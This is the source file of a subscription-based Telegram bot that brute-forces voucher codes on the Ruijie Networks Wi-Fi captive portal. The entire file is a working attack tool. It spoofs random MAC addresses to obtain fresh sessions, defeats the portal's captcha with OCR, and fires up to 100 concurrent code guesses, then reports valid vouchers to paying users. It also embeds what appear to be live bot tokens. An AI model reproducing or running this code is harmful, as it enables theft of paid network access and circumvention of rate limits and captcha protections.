import telebot
import asyncio
import aiohttp
import json
import base64
import random
import re
import os
import string
import time
import uuid
import cv2
import ddddocr
import numpy as np
from datetime import datetime, timedelta, timezone
from telebot.async_telebot import AsyncTeleBot
from aiohttp import web

# ========== CONFIG ==========
BOT_TOKEN = '8608876669:AAF2M1Otoq6peVS6OsmNnFmLjGnzrjeAH-8','8351350268:AAFVrxdthzfJyHgGgI0OmC20spcmkyq1g6A'
ADMIN_ID = 6621715335,7246565833
CHANNEL_ID = "-1002364805811"  # Derived from https://t.me/+rUbkkAwaEc8zOTI1 (Private channel link needs ID or bot must be admin)
CHANNEL_LINK = "https://t.me/+rUbkkAwaEc8zOTI1"
# ============================

bot = AsyncTeleBot(BOT_TOKEN)
user_data = {}
scan_tasks = {}
success_messages = {}
success_texts = {}
limited_messages = {}
limited_texts = {}
captcha_state = {}
session = None
_connector = None
CONCURRENCY = 100
_voucher_sem = None
_start_time = time.monotonic()

# ========== DATABASE (Simple JSON) ==========
DB_FILE = "users_db.json"

def load_db():
    if os.path.exists(DB_FILE):
        with open(DB_FILE, "r") as f:
            return json.load(f)
    return {}

def save_db(data):
    with open(DB_FILE, "w") as f:
        json.dump(data, f, indent=4)

db = load_db()

# ========== SUBSCRIPTION HELPERS ==========
def get_user_expiry(user_id):
    user_id = str(user_id)
    if user_id not in db:
        # First time user gets 1 day free trial
        expiry = (datetime.now(timezone.utc) + timedelta(days=1)).isoformat()
        db[user_id] = {"expiry": expiry, "trial_used": True}
        save_db(db)
        return datetime.fromisoformat(expiry)
    
    expiry_str = db[user_id].get("expiry")
    if not expiry_str:
        return None
    return datetime.fromisoformat(expiry_str)

def is_subscribed(user_id):
    if int(user_id) == ADMIN_ID:
        return True
    expiry = get_user_expiry(user_id)
    if not expiry:
        return False
    return datetime.now(timezone.utc) < expiry

async def check_join(user_id):
    if int(user_id) == ADMIN_ID:
        return True
    try:
        member = await bot.get_chat_member(CHANNEL_ID, user_id)
        if member.status in ['member', 'administrator', 'creator']:
            return True
    except Exception as e:
        print(f"Check join error: {e}")
        # If bot is not in channel or can't check, we might need to handle it.
        # For now, assume False if error occurs to force join.
    return False

# ========== WEB SERVER ==========
async def handle(request):
    return web.Response(text="Bot is awake and running 24/7!")

async def web_server():
    app = web.Application()
    app.router.add_get('/', handle)
    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.environ.get('BOT_PORT', 8099))
    site = web.TCPSite(runner, '0.0.0.0', port)
    await site.start()

# ========== BOT HANDLERS ==========

@bot.message_handler(commands=['start'])
async def start(message):
    chat_id = message.chat.id
    user_id = message.from_user.id
    
    # Check Channel Join
    if not await check_join(user_id):
        keyboard = telebot.types.InlineKeyboardMarkup()
        keyboard.add(telebot.types.InlineKeyboardButton("Join Channel", url=CHANNEL_LINK))
        keyboard.add(telebot.types.InlineKeyboardButton("Check Joined", callback_data="check_joined"))
        await bot.send_message(chat_id, "❌ Bot အသုံးပြုရန် Channel ကို အရင် Join ပေးပါဦး။", reply_markup=keyboard)
        return

    expiry = get_user_expiry(user_id)
    status_text = f"📅 Expiry: `{expiry.strftime('%Y-%m-%d %H:%M:%S')}`" if expiry else "❌ No Subscription"
    
    if chat_id not in user_data:
        user_data[chat_id] = {}
    
    keyboard = telebot.types.InlineKeyboardMarkup(row_width=1)
    btn_input = telebot.types.InlineKeyboardButton("📥 Enter Session URL", callback_data="input_url")
    btn_status = telebot.types.InlineKeyboardButton("📊 Status", callback_data="status")
    btn_found = telebot.types.InlineKeyboardButton("📜 Found Codes", callback_data="found")
    btn_stop = telebot.types.InlineKeyboardButton("🛑 Stop Scan", callback_data="stop")
    btn_buy = telebot.types.InlineKeyboardButton("💳 Buy Subscription", callback_data="buy_sub")
    
    keyboard.add(btn_input, btn_status, btn_found, btn_stop, btn_buy)
    
    await bot.send_message(
        chat_id,
        f"🚀 *Welcome to StarLink Bot!*\n\n"
        f"{status_text}\n\n"
        f"📌 *How to use:*\n"
        f"1️⃣ Use `/input <url>` to set session URL\n"
        f"2️⃣ Use `/scan <mode>` to start\n\n"
        f"*Scan Modes:*\n"
        f"• `/scan 6` - 6 digit codes (fast)\n"
        f"• `/scan 7` - 7 digit codes (medium)\n"
        f"• `/scan 8` - 8 digit codes (slow)\n"
        f"• `/scan all` - Alphanumeric codes\n"
        f"• `/scan ascii-lower` - Lowercase letters\n\n"
        f"📊 *Commands:*\n"
        f"/start - Menu\n"
        f"/input <url> - Set URL\n"
        f"/scan <mode> - Start scan\n"
        f"/stop - Stop scan\n"
        f"/status - Progress\n"
        f"/found - Found codes\n"
        f"/add <user_id> <days> - (Admin Only)",
        reply_markup=keyboard,
        parse_mode="Markdown"
    )

@bot.message_handler(commands=['add'])
async def add_user(message):
    if message.from_user.id != ADMIN_ID:
        return
    
    args = message.text.split()
    if len(args) < 3:
        await bot.reply_to(message, "❌ Usage: `/add <user_id> <days>`")
        return
    
    target_id = args[1]
    days = int(args[2])
    
    current_expiry = get_user_expiry(target_id)
    if current_expiry and current_expiry > datetime.now(timezone.utc):
        new_expiry = current_expiry + timedelta(days=days)
    else:
        new_expiry = datetime.now(timezone.utc) + timedelta(days=days)
    
    db[str(target_id)] = {"expiry": new_expiry.isoformat(), "trial_used": True}
    save_db(db)
    
    await bot.reply_to(message, f"✅ User `{target_id}` added {days} days.\nNew Expiry: `{new_expiry.strftime('%Y-%m-%d %H:%M:%S')}`")
    try:
        await bot.send_message(target_id, f"🎉 သင်၏ Subscription ကို {days} ရက် တိုးပေးလိုက်ပါပြီ။\nExpiry: `{new_expiry.strftime('%Y-%m-%d %H:%M:%S')}`")
    except:
        pass

@bot.message_handler(commands=['input'])
async def handle_input(message):
    user_id = message.from_user.id
    if not is_subscribed(user_id):
        await bot.reply_to(message, "❌ Subscription သက်တမ်းကုန်ဆုံးနေပါသည်။ ကျေးဇူးပြု၍ ဝယ်ယူပါ။")
        return
    
    args = message.text.split(maxsplit=1)
    if len(args) < 2:
        await bot.reply_to(
            message,
            "❌ *Usage:* `/input your_session_url`\n\nExample:\n`/input https://portal-as.ruijienetworks.com/api/auth/wifidog?stage=portal&gw_id=...`",
            parse_mode="Markdown"
        )
        return
    
    url = args[1].strip()
    chat_id = message.chat.id
    
    if chat_id not in user_data:
        user_data[chat_id] = {}
    
    await bot.reply_to(message, "🔄 Checking session URL...")
    
    if await check_session_url(session_url=url):
        user_data[chat_id]['session_url'] = url
        await bot.reply_to(
            message,
            f"✅ *Session URL saved!*\n\nNow use `/scan 6` or `/scan all` to start.",
            parse_mode="Markdown"
        )
    else:
        await bot.reply_to(
            message,
            "❌ *Invalid Session URL!*\n\nPlease check your URL and try again.",
            parse_mode="Markdown"
        )

@bot.message_handler(commands=['scan'])
async def scan(message):
    user_id = message.from_user.id
    if not is_subscribed(user_id):
        await bot.reply_to(message, "❌ Subscription သက်တမ်းကုန်ဆုံးနေပါသည်။ ကျေးဇူးပြု၍ ဝယ်ယူပါ။")
        return

    args = message.text.split(maxsplit=1)
    if len(args) < 2:
        await bot.reply_to(
            message,
            "❌ *Usage:* `/scan <6|7|8|all|ascii-lower>`\n\nExamples:\n`/scan 6` - 6 digit codes\n`/scan all` - Alphanumeric codes",
            parse_mode="Markdown"
        )
        return
    
    mode = args[1].lower()
    chat_id = message.chat.id
    
    if mode not in ["6", "7", "8", "all", "ascii-lower"]:
        await bot.reply_to(
            message,
            "❌ *Invalid mode!*\n\nUse: `6`, `7`, `8`, `all`, or `ascii-lower`",
            parse_mode="Markdown"
        )
        return
    
    if chat_id not in user_data or 'session_url' not in user_data[chat_id]:
        await bot.reply_to(
            message,
            "❌ *Please set session URL first!*\n\nUse `/input <your_url>`",
            parse_mode="Markdown"
        )
        return
    
    if chat_id in scan_tasks and not scan_tasks[chat_id]["task"].done():
        await bot.reply_to(
            message,
            "⚠️ *Scan already running!*\n\nUse `/stop` to stop it first.",
            parse_mode="Markdown"
        )
        return
    
    progress_msg = await bot.send_message(chat_id, "🔍 Scanning Codes...\n\n")
    scan_id = str(uuid.uuid4())
    
    task = asyncio.create_task(
        run_bruteforce(
            mode,
            chat_id,
            user_data[chat_id]['session_url'],
            scan_id,
            message=message,
            progress_msg=progress_msg
        )
    )
    
    scan_tasks[chat_id] = {
        "task": task,
        "stop": False,
        "scan_id": scan_id
    }

@bot.message_handler(commands=['stop'])
async def stop_scan(message):
    chat_id = message.chat.id
    data = scan_tasks.get(chat_id)
    
    if data and not data["task"].done():
        data["stop"] = True
        data["scan_id"] = None
        data["task"].cancel()
        success_messages.pop(chat_id, None)
        success_texts.pop(chat_id, None)
        limited_messages.pop(chat_id, None)
        limited_texts.pop(chat_id, None)
        await bot.reply_to(message, "🛑 *Scan stopped successfully!*", parse_mode="Markdown")
    else:
        await bot.reply_to(message, "ℹ️ *No scan is currently running.*", parse_mode="Markdown")

@bot.message_handler(commands=['status'])
async def status(message):
    chat_id = message.chat.id
    
    if chat_id not in scan_tasks:
        await bot.reply_to(
            message,
            f"📊 *Status*\n\nScan: `Not running`\nSession: `{'✅ Set' if chat_id in user_data and 'session_url' in user_data[chat_id] else '❌ Not set'}`\nFound: `{len(success_texts.get(chat_id, []))}`",
            parse_mode="Markdown"
        )
        return
    
    task_data = scan_tasks[chat_id]
    checked = task_data.get('checked', 0)
    total = task_data.get('total')
    mode = task_data.get('mode', 'unknown')
    speed = task_data.get('speed', 0)
    
    progress_text = format_progress(checked, total, speed, mode)
    await bot.reply_to(message, progress_text, parse_mode="Markdown")

@bot.message_handler(commands=['found'])
async def found_command(message):
    chat_id = message.chat.id
    codes = success_texts.get(chat_id, [])
    
    if not codes:
        await bot.reply_to(message, "📜 *No codes found yet.*", parse_mode="Markdown")
        return
    
    text = "📜 *Found Codes*\n\n"
    for code in codes[-20:]:
        text += f"• `{code}`\n"
    if len(codes) > 20:
        text += f"\n... and {len(codes) - 20} more."
    
    await bot.reply_to(message, text, parse_mode="Markdown")

# ========== CALLBACK HANDLER ==========
@bot.callback_query_handler(func=lambda call: True)
async def callback_handler(call):
    chat_id = call.message.chat.id
    user_id = call.from_user.id
    data = call.data
    
    if data == "check_joined":
        if await check_join(user_id):
            await bot.delete_message(chat_id, call.message.message_id)
            await start(call.message)
        else:
            await bot.answer_callback_query(call.id, "❌ Channel ကို Join မထားသေးပါ။", show_alert=True)

    elif data == "buy_sub":
        text = (
            "💳 *Subscription Plans:*\n\n"
            "• ၇ ရက်စာ - ၁၅၀၀၀ ကျပ်\n"
            "• ၃၀ ရက်စာ - ၃၀၀၀၀ ကျပ်\n\n"
            "ဝယ်ယူရန် Admin @Lord_fo_darkness ကို ဆက်သွယ်ပါ။\n"
            f"သင်၏ User ID: `{user_id}`"
        )
        await bot.send_message(chat_id, text, parse_mode="Markdown")
        await bot.answer_callback_query(call.id)

    elif data == "input_url":
        if not is_subscribed(user_id):
            await bot.answer_callback_query(call.id, "❌ Subscription သက်တမ်းကုန်ဆုံးနေပါသည်။", show_alert=True)
            return
        await bot.send_message(
            chat_id,
            "📥 *Enter Session URL*\n\nUse: `/input <your_session_url>`",
            parse_mode="Markdown"
        )
        await bot.answer_callback_query(call.id)
    
    elif data == "status":
        if chat_id not in scan_tasks:
            await bot.send_message(
                chat_id,
                f"📊 *Status*\n\nScan: `Not running`\nSession: `{'✅ Set' if chat_id in user_data and 'session_url' in user_data[chat_id] else '❌ Not set'}`\nFound: `{len(success_texts.get(chat_id, []))}`",
                parse_mode="Markdown"
            )
        else:
            task_data = scan_tasks[chat_id]
            checked = task_data.get('checked', 0)
            total = task_data.get('total')
            mode = task_data.get('mode', 'unknown')
            speed = task_data.get('speed', 0)
            await bot.send_message(chat_id, format_progress(checked, total, speed, mode), parse_mode="Markdown")
        await bot.answer_callback_query(call.id)
    
    elif data == "found":
        codes = success_texts.get(chat_id, [])
        if not codes:
            await bot.send_message(chat_id, "📜 *No codes found yet.*", parse_mode="Markdown")
        else:
            text = "📜 *Found Codes*\n\n"
            for code in codes[-20:]:
                text += f"• `{code}`\n"
            if len(codes) > 20:
                text += f"\n... and {len(codes) - 20} more."
            await bot.send_message(chat_id, text, parse_mode="Markdown")
        await bot.answer_callback_query(call.id)
    
    elif data == "stop":
        data_task = scan_tasks.get(chat_id)
        if data_task and not data_task["task"].done():
            data_task["stop"] = True
            data_task["scan_id"] = None
            data_task["task"].cancel()
            success_messages.pop(chat_id, None)
            success_texts.pop(chat_id, None)
            limited_messages.pop(chat_id, None)
            limited_texts.pop(chat_id, None)
            await bot.send_message(chat_id, "🛑 *Scan stopped!*", parse_mode="Markdown")
        else:
            await bot.send_message(chat_id, "ℹ️ *No scan running.*", parse_mode="Markdown")
        await bot.answer_callback_query(call.id)

# ========== SESSION CHECK ==========
async def check_session_url(session_url):
    headers = {
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'accept-language': 'en-US,en;q=0.9',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0'
    }
    try:
        async with session.get(session_url, allow_redirects=True, headers=headers) as response:
            text_ = str(response.url)
            if "sessionId" in text_:
                return True
            return False
    except:
        return False

# ========== CODE GENERATORS ==========
def digit_generator(length):
    return "".join(random.choice(string.digits) for _ in range(length))

strings_all = string.ascii_lowercase + string.digits
def all_generator(length=6):
    return "".join(random.choice(strings_all) for _ in range(length))

strings_ascii = string.ascii_lowercase
def ascii_generator(length=6):
    return "".join(random.choice(strings_ascii) for _ in range(length))

def iter_codes(mode):
    if mode in ["6", "7"]:
        length = int(mode)
        codes = [str(i).zfill(length) for i in range(10 ** length)]
        random.shuffle(codes)
        yield from codes
        return
    if mode == "8":
        while True:
            yield digit_generator(8)
    if mode == "ascii-lower":
        while True:
            yield ascii_generator(6)
    if mode == "all":
        while True:
            yield all_generator(6)
    raise ValueError(f"Unsupported scan mode: {mode}")

def format_progress(checked, total=None, speed=0, mode=""):
    speed_str = f"{speed:,.0f} codes/min"
    if total is not None:
        bar_length = 20
        percent = (checked / total) * 100
        filled = min(bar_length, int(percent / 5))
        bar = "█" * filled + "░" * (bar_length - filled)
        return (
            f"🔍 *Scanning {mode} Codes...*\n\n"
            f"📦 Checked: `{checked:,}/{total:,}`\n"
            f"📊 Progress: `{percent:.2f}%`\n"
            f"⚡ Speed: `{speed_str}`\n"
            f"`[{bar}]`"
        )
    return (
        f"🔍 *Scanning {mode} Codes...*\n\n"
        f"📦 Checked: `{checked:,}`\n"
        f"⚡ Speed: `{speed_str}`\n"
        f"📊 Status: `running...`"
    )

# ========== CAPTCHA FUNCTIONS ==========
def get_mac():
    first_byte = random.choice([0x02, 0x06, 0x0A, 0x0E])
    mac = [first_byte] + [random.randint(0x00, 0xff) for _ in range(5)]
    return ':'.join(f'{x:02x}' for x in mac)

def replace_mac(url, new_mac):
    return re.sub(r'(?<=mac=)[^&]+', new_mac, url)

async def get_session_id(session, session_url, previous_session_id=None):
    mac = get_mac()
    session_url = replace_mac(session_url, new_mac=mac)
    headers = {
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'accept-language': 'en-US,en;q=0.9',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0'
    }
    try:
        async with session.get(session_url, headers=headers, allow_redirects=True) as req:
            response = str(req.url)
            session_id = re.search(r"[?&]sessionId=([a-zA-Z0-9]+)", response)
            if session_id:
                return session_id.group(1)
            return previous_session_id
    except:
        return previous_session_id

_ocr = ddddocr.DdddOcr(show_ad=False)

def _ocr_sync(image_bytes):
    nparr = np.frombuffer(image_bytes, np.uint8)
    img = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
    if img is None:
        return None
    gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)
    blur = cv2.GaussianBlur(gray, (3, 3), 0)
    _, thresh = cv2.threshold(blur, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
    _, buffer = cv2.imencode('.png', thresh)
    result = _ocr.classification(buffer.tobytes())
    return result.upper()

async def Captcha_Text(image_bytes):
    return await asyncio.to_thread(_ocr_sync, image_bytes)

async def Captcha_Image(session, session_id):
    headers = {
        'authority': 'portal-as.ruijienetworks.com',
        'accept': 'image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8',
        'accept-language': 'en-US,en;q=0.9,my;q=0.8',
        'referer': f'https://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html?RES=./../expand/res/mrlev58jlgslg49ervu&IS_EG=0&sessionId={session_id}',
        'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Linux"',
        'sec-fetch-dest': 'image',
        'sec-fetch-mode': 'no-cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0'
    }
    url = f"https://portal-as.ruijienetworks.com/api/auth/captcha?sessionId={session_id}&_={int(time.time()*1000)}"
    try:
        async with session.get(url, headers=headers) as response:
            if response.status == 200:
                return await response.read()
    except:
        pass
    return None

async def perform_check(session_url, code, chat_id, scan_id, message=None, recheck=False):
    global session
    current_task = scan_tasks.get(chat_id)
    if not current_task or current_task.get("scan_id") != scan_id or current_task.get("stop"):
        return

    post_url = "https://portal-as.ruijienetworks.com/api/auth/voucher"
    headers = {
        'authority': 'portal-as.ruijienetworks.com',
        'accept': 'application/json, text/plain, */*',
        'content-type': 'application/json;charset=UTF-8',
        'origin': 'https://portal-as.ruijienetworks.com',
        'referer': 'https://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0'
    }

    session_id = await get_session_id(session, session_url)
    if not session_id:
        return

    response = None
    for _attempt in range(3):
        captcha_img = await Captcha_Image(session, session_id)
        if not captcha_img:
            session_id = await get_session_id(session, session_url, session_id)
            continue
        
        captcha_code = await Captcha_Text(captcha_img)
        if not captcha_code:
            continue

        data = {
            "voucherCode": code,
            "captcha": captcha_code,
            "sessionId": session_id
        }

        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as task_session:
            try:
                async with task_session.post(post_url, json=data, headers=headers) as req:
                    response = await req.text()
                    resp_json = json.loads(response)
            except Exception as e:
                continue

        if response and 'request limited' in response:
            continue
        break

    if response and 'logonUrl' in response:
        if recheck:
            return code

        if chat_id not in success_texts:
            success_texts[chat_id] = []
        if code not in success_texts[chat_id]:
            success_texts[chat_id].append(code)
        
        code_line = "\n".join(success_texts[chat_id])
        
        if message:
            try:
                if chat_id not in success_messages:
                    sent = await bot.send_message(
                        chat_id=message.chat.id,
                        text=f"✅ *Success Codes:*\n\n`{code_line}`",
                        parse_mode="Markdown"
                    )
                    success_messages[chat_id] = sent.message_id
                else:
                    try:
                        await bot.edit_message_text(
                            chat_id=message.chat.id,
                            message_id=success_messages[chat_id],
                            text=f"✅ *Success Codes:*\n\n`{code_line}`",
                            parse_mode="Markdown"
                        )
                    except:
                        sent = await bot.send_message(
                            chat_id=message.chat.id,
                            text=f"✅ *Success Codes:*\n\n`{code_line}`",
                            parse_mode="Markdown"
                        )
                        success_messages[chat_id] = sent.message_id
            except Exception as e:
                print(f"Success Message Error: {e}")

# ========== BRUTEFORCE ==========
BATCH_SIZE = 1000

async def run_bruteforce(mode, chat_id, session_url, scan_id, message=None, progress_msg=None):
    try:
        code_iter = iter_codes(mode)
    except ValueError as e:
        await bot.send_message(chat_id, str(e))
        return
    
    total = 10 ** int(mode) if mode in ["6", "7"] else None
    checked = 0
    scan_start = time.monotonic()
    global _voucher_sem
    
    if _voucher_sem is None:
        _voucher_sem = asyncio.Semaphore(CONCURRENCY)
    
    if chat_id in scan_tasks:
        scan_tasks[chat_id]['mode'] = mode
        scan_tasks[chat_id]['total'] = total
        scan_tasks[chat_id]['checked'] = 0

    try:
        while True:
            current_task = scan_tasks.get(chat_id)
            if not current_task or current_task.get("scan_id") != scan_id:
                return
            if current_task.get("stop"):
                scan_tasks.pop(chat_id, None)
                success_messages.pop(chat_id, None)
                success_texts.pop(chat_id, None)
                return

            batch = []
            for _ in range(BATCH_SIZE):
                try:
                    batch.append(next(code_iter))
                except StopIteration:
                    break
            if not batch:
                break

            async def _check(code):
                async with _voucher_sem:
                    return await perform_check(
                        session_url, code, chat_id, scan_id, message=message
                    )

            await asyncio.gather(*[_check(code) for code in batch], return_exceptions=True)

            checked += len(batch)
            
            if chat_id in scan_tasks:
                scan_tasks[chat_id]['checked'] = checked

            elapsed = time.monotonic() - scan_start
            speed = (checked / elapsed * 60) if elapsed > 0 else 0
            
            if chat_id in scan_tasks:
                scan_tasks[chat_id]['speed'] = speed

            if checked % 100 == 0:
                text = format_progress(checked, total, speed, mode)
                try:
                    await bot.edit_message_text(
                        chat_id=chat_id,
                        message_id=progress_msg.message_id,
                        text=text,
                        parse_mode="Markdown"
                    )
                except Exception:
                    try:
                        new_msg = await bot.send_message(chat_id, text, parse_mode="Markdown")
                        progress_msg.message_id = new_msg.message_id
                    except Exception as err:
                        print(f"Progress Message Error: {err}")

        if progress_msg:
            finish_text = (
                "✅ *Scanning Completed!*\n\n"
                f"📦 Checked: `{checked:,}`\n"
                "📊 Progress: `100%`\n"
                f"🔍 Mode: `{mode}`\n"
                f"🎯 Found: `{len(success_texts.get(chat_id, []))}` codes"
            )
            try:
                await bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=progress_msg.message_id,
                    text=finish_text,
                    parse_mode="Markdown"
                )
            except:
                try:
                    await bot.send_message(chat_id, finish_text, parse_mode="Markdown")
                except Exception as err:
                    print(f"Progress Finish Message Error: {err}")
        
        scan_tasks.pop(chat_id, None)
        success_messages.pop(chat_id, None)
        limited_messages.pop(chat_id, None)
        
    finally:
        scan_tasks.pop(chat_id, None)
        success_messages.pop(chat_id, None)
        limited_messages.pop(chat_id, None)

# ========== POLLING ==========
async def start_polling():
    backoff = 5
    while True:
        try:
            await bot.infinity_polling(timeout=20, request_timeout=20)
            return
        except (aiohttp.ClientError, asyncio.TimeoutError) as e:
            print(f"Polling connection error: {e}. Reconnecting in {backoff}s...")
            await asyncio.sleep(backoff)
            backoff = min(backoff * 2, 60)
        except Exception as e:
            print(f"Unexpected polling error: {e}. Reconnecting in {backoff}s...")
            await asyncio.sleep(backoff)
            backoff = min(backoff * 2, 60)

# ========== MAIN ==========
async def main():
    global session, _connector
    timeout = aiohttp.ClientTimeout(total=30)
    _connector = aiohttp.TCPConnector(
        limit=2000,
        ttl_dns_cache=300,
        ssl=False
    )
    session = aiohttp.ClientSession(
        timeout=timeout,
        connector=_connector,
        connector_owner=False
    )
    try:
        asyncio.create_task(web_server())
        await start_polling()
    finally:
        await session.close()
        await _connector.close()

if __name__ == '__main__':
    asyncio.run(main())
